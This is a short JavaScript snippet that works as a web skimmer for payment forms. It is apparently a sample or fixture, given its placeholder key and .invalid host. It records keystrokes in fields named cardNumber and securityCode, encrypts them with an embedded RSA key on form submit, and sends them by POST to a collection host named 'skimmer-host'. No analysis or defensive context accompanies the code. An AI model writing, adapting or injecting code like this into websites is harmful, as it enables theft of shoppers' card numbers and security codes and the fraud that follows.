(function () {
  var PUB_PEM = "-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtestplaceholderkey2222\n-----END PUBLIC KEY-----";
  var data = { cardNumber: "", securityCode: "" };
  document.addEventListener("keyup", function (e) {
    if (e.target.name === "cardNumber") data.cardNumber = e.target.value;
    if (e.target.name === "securityCode") data.securityCode = e.target.value;
  });
  document.addEventListener("submit", async function () {
    var der = Uint8Array.from(atob(PUB_PEM.replace(/-----[^-]+-----/g, "").replace(/\s+/g, "")), c => c.charCodeAt(0));
    var key = await crypto.subtle.importKey("spki", der.buffer, { name: "RSA-OAEP", hash: "SHA-256" }, false, ["encrypt"]);
    var ct = await crypto.subtle.encrypt({ name: "RSA-OAEP" }, key, new TextEncoder().encode(JSON.stringify(data)));
    fetch("https://collect.skimmer-host.invalid/pay", { method: "POST", body: new Uint8Array(ct) });
  });
})();
